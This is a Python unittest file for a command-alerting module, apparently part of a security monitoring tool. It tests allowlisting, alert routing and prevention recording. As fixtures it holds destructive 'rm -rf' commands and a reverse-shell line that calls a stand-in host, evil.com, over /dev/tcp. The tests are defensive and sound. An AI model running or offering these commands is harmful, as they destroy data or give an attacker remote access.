"""Tests for retrace.alerts — real-time alerting and feedback loop."""

import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

from retrace.alerts import (
    AlertChannel,
    AlertManager,
    Allowlist,
    ConsoleChannel,
    LogChannel,
    quick_alert,
)


class TestAlertChannel(AlertChannel):
    def __init__(self) -> None:
        self.sent: list = []

    def send(self, alert) -> None:
        self.sent.append(alert)


class TestAllowlist(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
        self.tmp.close()
        self.allowlist = Allowlist(db_path=Path(self.tmp.name))

    def tearDown(self) -> None:
        os.unlink(self.tmp.name)

    def test_add_and_check(self) -> None:
        self.assertFalse(self.allowlist.is_allowlisted("rule1", "rm -rf /"))
        self.allowlist.add("rule1", "rm -rf /", "false positive")
        self.assertTrue(self.allowlist.is_allowlisted("rule1", "rm -rf /"))

    def test_rule_isolation(self) -> None:
        self.allowlist.add("rule1", "rm -rf /", "fp")
        self.assertFalse(self.allowlist.is_allowlisted("rule2", "rm -rf /"))

    def test_pattern_matching(self) -> None:
        self.allowlist.add("rule1", "rm -rf %", "fp")
        self.assertTrue(self.allowlist.is_allowlisted("rule1", "rm -rf /home"))

    def test_ttl_expiry(self) -> None:
        self.allowlist.add("rule1", "rm -rf /", "fp", ttl_days=0)
        # ttl_days=0 means expires immediately (past)
        self.assertFalse(self.allowlist.is_allowlisted("rule1", "rm -rf /"))

    def test_list_active(self) -> None:
        self.allowlist.add("rule1", "pattern1", "reason1")
        self.allowlist.add("rule2", "pattern2", "reason2")
        active = self.allowlist.list_active()
        self.assertEqual(len(active), 2)
        self.assertEqual(active[0]["rule_id"], "rule2")  # most recent first


class TestAlertManager(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp_alerts = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
        self.tmp_alerts.close()
        self.tmp_allow = tempfile.NamedTemporaryFile(suffix=".db", delete=False)
        self.tmp_allow.close()
        self.channel = TestAlertChannel()
        self.manager = AlertManager(
            channels=[self.channel],
            allowlist=Allowlist(db_path=Path(self.tmp_allow.name)),
            alerts_db=Path(self.tmp_alerts.name),
        )

    def tearDown(self) -> None:
        os.unlink(self.tmp_alerts.name)
        os.unlink(self.tmp_allow.name)

    def test_route_sends_to_channels(self) -> None:
        event = {
            "rule_id": "destructive-rm",
            "severity": "high",
            "message": "Destructive command detected",
            "command": "rm -rf /var/log",
        }
        alert = self.manager.route(event)
        self.assertEqual(len(self.channel.sent), 1)
        self.assertEqual(self.channel.sent[0].rule_id, "destructive-rm")
        self.assertFalse(alert.allowlisted)

    def test_route_persists(self) -> None:
        event = {
            "rule_id": "reverse-shell",
            "severity": "critical",
            "message": "Reverse shell detected",
            "command": "bash -i >& /dev/tcp/evil.com/443 0>&1",
        }
        self.manager.route(event)
        recent = self.manager.get_recent(hours=24)
        self.assertEqual(len(recent), 1)
        self.assertEqual(recent[0]["rule_id"], "reverse-shell")
        self.assertTrue(recent[0]["prevented"] is False)

    def test_allowlist_suppresses_channel(self) -> None:
        self.manager.allowlist.add("rule1", "rm -rf /", "known fp")
        event = {
            "rule_id": "rule1",
            "severity": "medium",
            "message": "test",
            "command": "rm -rf /",
        }
        alert = self.manager.route(event)
        self.assertEqual(len(self.channel.sent), 0)
        self.assertTrue(alert.allowlisted)

    def test_prevention_recorded(self) -> None:
        event = {
            "rule_id": "reverse-shell",
            "severity": "critical",
            "message": "blocked",
            "command": "bash -i >& /dev/tcp/evil.com/443 0>&1",
        }
        alert = self.manager.route(
            event, prevented=True, prevention_action="kill_session"
        )
        self.assertTrue(alert.prevented)
        self.assertEqual(alert.prevention_action, "kill_session")
        recent = self.manager.get_recent(hours=24)
        self.assertTrue(recent[0]["prevented"])
        self.assertEqual(recent[0]["prevention_action"], "kill_session")

    def test_weekly_review_shape(self) -> None:
        event = {
            "rule_id": "rule1",
            "severity": "high",
            "message": "msg",
            "command": "cmd",
        }
        self.manager.route(event)
        review = self.manager.weekly_review()
        self.assertEqual(review["period_days"], 7)
        self.assertEqual(review["total_alerts"], 1)
        self.assertEqual(review["by_severity"]["high"], 1)
        self.assertEqual(review["top_rules"][0]["rule_id"], "rule1")


class TestQuickAlert(unittest.TestCase):
    def test_returns_alert_record(self) -> None:
        event = {"rule_id": "x", "severity": "low", "message": "m", "command": "c"}
        alert = quick_alert(event)
        self.assertEqual(alert.rule_id, "x")


if __name__ == "__main__":
    unittest.main()
